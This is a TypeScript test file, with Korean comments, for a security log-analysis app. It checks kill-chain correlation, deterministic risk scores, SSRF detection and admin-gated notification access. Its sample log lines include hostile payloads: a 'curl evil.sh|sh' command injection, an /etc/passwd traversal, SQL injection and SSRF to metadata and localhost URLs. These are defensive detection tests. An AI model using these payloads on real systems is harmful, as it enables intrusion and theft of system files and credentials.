/**
 * P2(F06) 상관분석·결정론 점수 엔진 검증 테스트.
 *
 * 실행: `npm test` (node --import tsx --test tests/*.test.ts)
 *
 * 검증 항목(개선계획 P2 완료 조건):
 * 1. 같은 IP·자산의 연속 3단계 공격 → killChainId 1개
 * 2. 서로 다른 IP의 무관한 이벤트 → 연결되지 않음
 * 3. 입력 순서를 섞어도 점수와 ID 동일
 * 4. 시간 창을 넘는 이벤트 → 분리
 * Plus: 점수 엔진 단일화(서버 수집 점수 = 프론트 computeEventRisk 감쇠 제외 등가),
 *       SSRF 파라미터 허용목록 확장, 알림 API allowlist 게이트.
 *
 * 모든 요청은 로컬 임시 포트(127.0.0.1) 프로세스 내 Express 앱으로만 보낸다.
 */
import { test } from 'node:test';
import assert from 'node:assert/strict';
import type { AddressInfo } from 'node:net';
import type { Express } from 'express';
import { createApiApp } from '../server/app.ts';
import { computeKillChains } from '../src/data/knowledgeBase.ts';
import { computeEventRisk, computeIngestionEventScore } from '../src/lib/riskScore.ts';
import { groupKillChainFlows, stableHashHex, buildKillChainId } from '../src/lib/killChain.ts';
import type { AnalyzedEvent, EnrichedSecurityEvent } from '../src/types/security.ts';
// [F07] 인증 게이트 도입에 따라 보호된 API 테스트는 데모 세션 쿠키를 동반해야 한다.
import { signInDev, authHeaders } from './testAuth.ts';

// LLM 비활성 보장: 분석 경로는 항상 로컬 폴백(시그니처/휴리스틱)이다.
delete process.env.GEMINI_API_KEY;

async function startApp(app: Express): Promise<{ origin: string; close: () => Promise<void> }> {
  const server = app.listen(0, '127.0.0.1');
  await new Promise<void>((resolve) => server.once('listening', resolve));
  const address = server.address();
  if (!address || typeof address === 'string') throw new Error('임시 포트 할당 실패');
  const { port } = address as AddressInfo;
  return {
    origin: `http://127.0.0.1:${port}`,
    close: () =>
      new Promise<void>((resolve, reject) => {
        server.close((err) => (err ? reject(err) : resolve()));
      }),
  };
}

async function postAnalyze(origin: string, body: unknown): Promise<unknown> {
  // [F07] /api/analyze-logs는 인증 필수 — 테넌트 'test'의 admin 세션으로 호출한다.
  const cookie = await signInDev(origin, 'admin@test.local');
  const resp = await fetch(`${origin}/api/analyze-logs`, {
    method: 'POST',
    headers: authHeaders(cookie, { 'content-type': 'application/json' }),
    body: JSON.stringify(body),
  });
  assert.equal(resp.status, 200);
  return (await resp.json()) as unknown;
}

interface AnalyzedJson {
  id: string;
  timestamp: string;
  sourceIp: string;
  assetId: string;
  attackId: string;
  tacticId: string;
  assetRiskScore: number;
  killChainId?: string;
  rawLog: string;
  [key: string]: unknown;
}

/** 결정론적 테스트용 AnalyzedEvent 생성 헬퍼. */
function makeEvent(
  id: string,
  overrides: Partial<AnalyzedEvent> & { timestamp: string; tacticId: string }
): AnalyzedEvent {
  return {
    id,
    sourceType: 'WAF',
    deviceCategory: '단일 보안장비',
    assetId: 'asset-target-1',
    sourceIp: '203.0.113.66',
    rawLog: `probe ${id}`,
    attackId: `T-${overrides.tacticId}`,
    capecId: 'CAPEC-1',
    cweId: 'CWE-89',
    matchedBy: 'Local Heuristic',
    confidence: 90,
    baseSeverityScore: 8,
    assetRiskScore: 12.5,
    suppressedAsNoise: false,
    reasoningKo: '테스트',
    ...overrides,
  };
}

const T0 = Date.parse('2026-12-28T10:00:00Z');
const iso = (offsetMin: number) => new Date(T0 + offsetMin * 60_000).toISOString();

// ---------------------------------------------------------------------------
// 완료 조건 1: 같은 IP·자산의 연속 3단계 공격 → killChainId 1개
// ---------------------------------------------------------------------------

test('F06: 같은 IP·자산 3단계 연속 공격은 킬체인 1개(killChainId 1개)로 묶인다', () => {
  const events = [
    makeEvent('EVT-A', { timestamp: iso(0), tacticId: 'TA0001', attackId: 'T1190' }),
    makeEvent('EVT-B', { timestamp: iso(5), tacticId: 'TA0002', attackId: 'T1059' }),
    makeEvent('EVT-C', { timestamp: iso(10), tacticId: 'TA0003', attackId: 'T1068' }),
  ];
  const chains = computeKillChains(events);
  assert.equal(chains.length, 1, '3단계 공격은 킬체인 1개여야 한다');
  assert.equal(chains[0].stages.length, 3);
  assert.match(chains[0].id, /^KC-[0-9A-F]{12}$/, 'ID는 결정론적 해시 형식이어야 한다');
});

// ---------------------------------------------------------------------------
// 완료 조건 2: 서로 다른 IP의 무관한 이벤트 → 연결되지 않음
// ---------------------------------------------------------------------------

test('F06: 서로 다른 공격자 IP는 하나의 킬체인으로 연결되지 않는다', () => {
  const events = [
    makeEvent('EVT-IP1-A', { timestamp: iso(0), tacticId: 'TA0001', attackId: 'T1190', sourceIp: '203.0.113.10' }),
    makeEvent('EVT-IP1-B', { timestamp: iso(2), tacticId: 'TA0002', attackId: 'T1059', sourceIp: '203.0.113.10' }),
    makeEvent('EVT-IP2-A', { timestamp: iso(1), tacticId: 'TA0001', attackId: 'T1190', sourceIp: '198.51.100.20' }),
    makeEvent('EVT-IP2-B', { timestamp: iso(3), tacticId: 'TA0002', attackId: 'T1059', sourceIp: '198.51.100.20' }),
  ];
  const chains = computeKillChains(events);
  assert.equal(chains.length, 2, 'IP가 다르면 킬체인도 분리되어야 한다');
  assert.notEqual(chains[0].id, chains[1].id);
  assert.ok(chains.every((c) => c.sourceIp === '203.0.113.10' || c.sourceIp === '198.51.100.20'));
});

test('F06: 같은 IP라도 대상 자산이 다르면 하나의 킬체인으로 묶지 않는다', () => {
  const events = [
    makeEvent('EVT-AS1-A', { timestamp: iso(0), tacticId: 'TA0001', attackId: 'T1190', assetId: 'asset-web' }),
    makeEvent('EVT-AS1-B', { timestamp: iso(2), tacticId: 'TA0002', attackId: 'T1059', assetId: 'asset-web' }),
    makeEvent('EVT-AS2-A', { timestamp: iso(1), tacticId: 'TA0001', attackId: 'T1190', assetId: 'asset-db' }),
    makeEvent('EVT-AS2-B', { timestamp: iso(3), tacticId: 'TA0002', attackId: 'T1059', assetId: 'asset-db' }),
  ];
  const chains = computeKillChains(events);
  assert.equal(chains.length, 2, '대상 자산이 다르면 킬체인이 분리되어야 한다');
});

// ---------------------------------------------------------------------------
// 완료 조건 3: 입력 순서를 섞어도 점수와 ID 동일
// ---------------------------------------------------------------------------

test('F06: 입력 순서를 섞어도 킬체인 ID·점수·스테이지가 동일하다', () => {
  const events = [
    makeEvent('EVT-A', { timestamp: iso(0), tacticId: 'TA0001', attackId: 'T1190' }),
    makeEvent('EVT-B', { timestamp: iso(5), tacticId: 'TA0002', attackId: 'T1059' }),
    makeEvent('EVT-C', { timestamp: iso(10), tacticId: 'TA0003', attackId: 'T1068' }),
  ];
  const base = computeKillChains(events);
  const shuffled = computeKillChains([events[2], events[0], events[1]]);
  assert.deepEqual(shuffled, base, '순서 셔플은 결과(ID·점수·스테이지)에 영향을 주면 안 된다');

  // 다른 순열로 재확인
  const shuffled2 = computeKillChains([events[1], events[2], events[0]]);
  assert.deepEqual(shuffled2, base);
});

// ---------------------------------------------------------------------------
// 완료 조건 4: 시간 창을 넘는 이벤트 → 분리
// ---------------------------------------------------------------------------

test('F06: 30분 시간 창을 넘는 이벤트는 새 킬체인으로 분리된다', () => {
  // 세그먼트별 2개 전술씩 — 창 이내면 1개 체인, 초과면 2개 체인으로 분리된다.
  const make = () => [
    makeEvent('EVT-A1', { timestamp: iso(0), tacticId: 'TA0001', attackId: 'T1190' }),
    makeEvent('EVT-A2', { timestamp: iso(5), tacticId: 'TA0002', attackId: 'T1059' }),
    makeEvent('EVT-B1', { timestamp: iso(60), tacticId: 'TA0003', attackId: 'T1068' }),
    makeEvent('EVT-B2', { timestamp: iso(65), tacticId: 'TA0004', attackId: 'T1548' }),
  ];

  const withinWindow = computeKillChains(make(), { windowMinutes: 70 });
  assert.equal(withinWindow.length, 1, '구간 간격 55분 < 70분 창 → 1개 체인');

  const beyondWindow = computeKillChains(make(), { windowMinutes: 30 });
  assert.equal(beyondWindow.length, 2, '구간 간격 55분 > 30분 창 → 2개로 분리');
  assert.notEqual(beyondWindow[0].id, beyondWindow[1].id);
  assert.equal(beyondWindow[0].stages.length, 2);
  assert.equal(beyondWindow[1].stages.length, 2);
});

test('F06: 시간 창은 설정값(분)으로 조정 가능하다', () => {
  const events = [
    makeEvent('EVT-C1', { timestamp: iso(0), tacticId: 'TA0001', attackId: 'T1190' }),
    makeEvent('EVT-C2', { timestamp: iso(5), tacticId: 'TA0002', attackId: 'T1059' }),
    makeEvent('EVT-C3', { timestamp: iso(45), tacticId: 'TA0003', attackId: 'T1068' }),
    makeEvent('EVT-C4', { timestamp: iso(50), tacticId: 'TA0004', attackId: 'T1548' }),
  ];
  assert.equal(computeKillChains(events, { windowMinutes: 60 }).length, 1, '60분 창이면 1개');
  assert.equal(computeKillChains(events, { windowMinutes: 30 }).length, 2, '30분 창이면 2개');
});

test('F06: 테넌트 스코프가 다르면 같은 IP·자산 이벤트도 분리된다', () => {
  const events = [
    makeEvent('EVT-T1', { timestamp: iso(0), tacticId: 'TA0001', attackId: 'T1190' }),
    makeEvent('EVT-T2', { timestamp: iso(2), tacticId: 'TA0002', attackId: 'T1059' }),
  ];
  const tenantA = computeKillChains(events, { tenantId: 'tenant-a' });
  const tenantB = computeKillChains(events, { tenantId: 'tenant-b' });
  assert.equal(tenantA.length, 1);
  assert.equal(tenantB.length, 1);
  assert.notEqual(tenantA[0].id, tenantB[0].id, '테넌트가 다르면 킬체인 ID도 달라야 한다');
});

test('F06: groupKillChainFlows는 UNKNOWN/억제 이벤트를 제외한다(F04 정책 유지)', () => {
  const flows = groupKillChainFlows([
    makeEvent('EVT-K1', { timestamp: iso(0), tacticId: 'TA0001', attackId: 'T1190' }),
    makeEvent('EVT-K2', { timestamp: iso(1), tacticId: 'UNKNOWN', attackId: 'UNKNOWN' }),
    makeEvent('EVT-K3', { timestamp: iso(2), tacticId: 'TA0002', attackId: 'T1059', suppressedAsNoise: true }),
  ]);
  // UNKNOWN 1건만 남으므로 전술 1개 → 흐름 1개(킬체인 승격은 computeKillChains에서 2개 이상일 때)
  assert.equal(flows.length, 1);
  assert.equal(flows[0].uniqueTacticCount, 1);
});

// ---------------------------------------------------------------------------
// 점수 엔진 단일화: 서버 수집 점수와 프론트 computeEventRisk의 등가성
// ---------------------------------------------------------------------------

test('F06: computeIngestionEventScore는 computeEventRisk(감쇠=1)과 동일하다', () => {
  const event: EnrichedSecurityEvent = {
    id: 'EVT-EQ-1',
    timestamp: '2026-12-28T10:00:00.000Z',
    sourceType: 'WAF',
    srcIp: '203.0.113.66',
    dstAsset: {
      assetId: 'asset-1',
      name: '테스트 자산',
      tier: 'Production Edge',
      criticalityWeight: 1,
      ports: [443],
      techStack: [],
      ownerTeam: 'Platform',
    },
    dstPort: 443,
    attackType: 'SQL Injection',
    attackId: 'T1190',
    tacticId: 'TA0001',
    capecId: 'CAPEC-66',
    cweId: 'CWE-89',
    labelStatus: 'AI_PRELABELED',
    confidence: 88,
    baseSeverity: 8.5,
    assetWeight: 1,
    riskScore: 0,
    rawLogMasked: 'GET /?q=union select password from users HTTP/1.1" 200',
    reasoningKo: '테스트',
  };
  // now = 이벤트 시각 → 시간 감쇠 e^0 = 1
  const front = computeEventRisk(event, new Date(event.timestamp));
  const server = computeIngestionEventScore({
    baseSeverity: event.baseSeverity,
    confidence: event.confidence,
    rawLog: event.rawLogMasked,
    assetMultiplier: event.assetWeight,
  });
  assert.equal(server, Math.round(front.eventScore * 10) / 10);
});

test('F06: UNKNOWN(baseSeverity=0)은 수집 점수가 0이다', () => {
  const score = computeIngestionEventScore({ baseSeverity: 0, confidence: 0, rawLog: 'x' });
  assert.equal(score, 0);
});

// ---------------------------------------------------------------------------
// 서버 파이프라인 결정론: 순서 셔플 재분석 → 동일 이벤트 ID·점수·킬체인 시드
// ---------------------------------------------------------------------------

test('F06: 서버 analyze-logs 재분석(순서 셔플)은 동일 이벤트 ID·점수·KCG 시드를 반환한다', async () => {
  const { origin, close } = await startApp(createApiApp());
  try {
    const lines = [
      `2026-12-28T10:00:0${1}Z 203.0.113.66 GET /login?q=union select 1 from users HTTP/1.1" 403`,
      `2026-12-28T10:00:0${2}Z 203.0.113.66 POST /api/exec cmd=;curl evil.sh|sh HTTP/1.1" 200`,
      `2026-12-28T10:00:0${3}Z 203.0.113.66 GET /admin/../../etc/passwd HTTP/1.1" 404`,
    ];
    const baseResp = (await postAnalyze(origin, { rawLogs: lines.join('\n'), sourceType: 'WAF', fileFormat: 'auto' })) as {
      events: AnalyzedJson[];
    };
    const shuffledResp = (await postAnalyze(origin, {
      rawLogs: [lines[2], lines[0], lines[1]].join('\n'),
      sourceType: 'WAF',
      fileFormat: 'auto',
    })) as { events: AnalyzedJson[] };

    assert.equal(baseResp.events.length, 3);
    assert.equal(shuffledResp.events.length, 3);

    // rawLog 기준으로 이벤트를 매칭해 비교
    const byLog = (events: AnalyzedJson[]) => new Map(events.map((e) => [e.rawLog, e]));
    const baseByLog = byLog(baseResp.events);
    for (const evt of shuffledResp.events) {
      const counterpart = baseByLog.get(evt.rawLog);
      assert.ok(counterpart, `셔플 재분석에서 원본 라인이 누락됨: ${evt.rawLog}`);
      assert.equal(evt.id, counterpart.id, '이벤트 ID는 재분석 시 동일해야 한다');
      assert.equal(evt.assetRiskScore, counterpart.assetRiskScore, '점수는 재분석 시 동일해야 한다');
      assert.equal(evt.killChainId, counterpart.killChainId, '킬체인 시드는 재분석 시 동일해야 한다');
    }

    // 양쪽 이벤트 집합으로 킬체인을 계산해도 동일해야 한다
    const baseChains = computeKillChains(baseResp.events as unknown as AnalyzedEvent[]);
    const shuffledChains = computeKillChains(shuffledResp.events as unknown as AnalyzedEvent[]);
    assert.deepEqual(shuffledChains, baseChains, '서버 이벤트 집합의 킬체인도 순서 무관해야 한다');
  } finally {
    await close();
  }
});

// ---------------------------------------------------------------------------
// 잔여 위험 저감: SSRF 파라미터 허용목록 확장, 알림 API allowlist
// ---------------------------------------------------------------------------

async function analyzeSingle(origin: string, line: string): Promise<AnalyzedJson & { attackId: string }> {
  const resp = await postAnalyze(origin, { rawLogs: line, sourceType: 'WAF', fileFormat: 'auto' });
  const events = (resp as { events: AnalyzedJson[] }).events;
  assert.equal(events.length, 1);
  return events[0];
}

test('위험 저감: 확장된 파라미터별칭(target_url) 경유 내부 호스트 SSRF 탐지', async () => {
  const { origin, close } = await startApp(createApiApp());
  try {
    const evt = await analyzeSingle(origin, 'GET /api/proxy?target_url=http://127.0.0.1:9000/latest/meta-data');
    assert.equal(evt.cweId, 'CWE-918');
  } finally {
    await close();
  }
});

test('위험 저감: continue 파라미터 경유 localhost SSRF 탐지', async () => {
  const { origin, close } = await startApp(createApiApp());
  try {
    const evt = await analyzeSingle(origin, 'GET /oauth/callback?continue=http://localhost/admin');
    assert.equal(evt.cweId, 'CWE-918');
  } finally {
    await close();
  }
});

test('위험 저감: 알림 API는 관리자 인증 없이는 접근 불가(401/403)이고 미설정 시 503이다', async () => {
  const previousNodeEnv = process.env.NODE_ENV;
  process.env.NODE_ENV = 'test';
  // Telegram 미설정 상태 보장 — admin 인증 통과 후에도 503이 반환되어야 한다.
  const previousToken = process.env.TELEGRAM_BOT_TOKEN;
  const previousChat = process.env.TELEGRAM_CHAT_ID;
  delete process.env.TELEGRAM_BOT_TOKEN;
  delete process.env.TELEGRAM_CHAT_ID;
  const { origin, close } = await startApp(createApiApp());
  try {
    // 1) 미인증 → 401 (F07: 인증 전 접근 차단 — 기존 404 allowlist 게이트를 대체)
    const anonResp = await fetch(`${origin}/api/notify/telegram`, {
      method: 'POST',
      headers: { 'content-type': 'application/json', 'x-tenant-id': 'default' },
      body: JSON.stringify({ text: 'allowlist 테스트' }),
    });
    assert.equal(anonResp.status, 401, '미인증 사용자는 알림 API에 접근할 수 없어야 한다');

    // 2) analyst 세션 → 403 (F07: role 기반 인가 — admin 전용)
    const analystCookie = await signInDev(origin, 'analyst@test.local');
    const analystResp = await fetch(`${origin}/api/notify/telegram`, {
      method: 'POST',
      headers: authHeaders(analystCookie, { 'content-type': 'application/json' }),
      body: JSON.stringify({ text: '권한 없음 테스트' }),
    });
    assert.equal(analystResp.status, 403, 'analyst는 알림 API를 호출할 수 없어야 한다');

    // 3) admin 세션 + Telegram 미설정 → 503 (기능은 활성화되되 설정 안내 반환)
    const adminCookie = await signInDev(origin, 'admin@test.local');
    const adminResp = await fetch(`${origin}/api/notify/telegram`, {
      method: 'POST',
      headers: authHeaders(adminCookie, { 'content-type': 'application/json' }),
      body: JSON.stringify({ text: 'admin 테스트' }),
    });
    assert.equal(adminResp.status, 503, '미설정 환경에서는 503이 반환되어야 한다');
  } finally {
    await close();
    if (previousToken === undefined) delete process.env.TELEGRAM_BOT_TOKEN;
    else process.env.TELEGRAM_BOT_TOKEN = previousToken;
    if (previousChat === undefined) delete process.env.TELEGRAM_CHAT_ID;
    else process.env.TELEGRAM_CHAT_ID = previousChat;
    if (previousNodeEnv === undefined) delete process.env.NODE_ENV;
    else process.env.NODE_ENV = previousNodeEnv;
  }
});

// ---------------------------------------------------------------------------
// 해시 헬퍼 결정론 sanity
// ---------------------------------------------------------------------------

test('F06: stableHashHex/buildKillChainId는 동일 입력 → 동일 출력(순서 무관 재료 조립)', () => {
  assert.equal(stableHashHex('tenant|ip|asset|t1|t2'), stableHashHex('tenant|ip|asset|t1|t2'));
  assert.notEqual(stableHashHex('tenant|ip|asset|t1'), stableHashHex('tenant|ip|asset|t2'));
  assert.match(buildKillChainId('payload'), /^KC-[0-9A-F]{12}$/);
});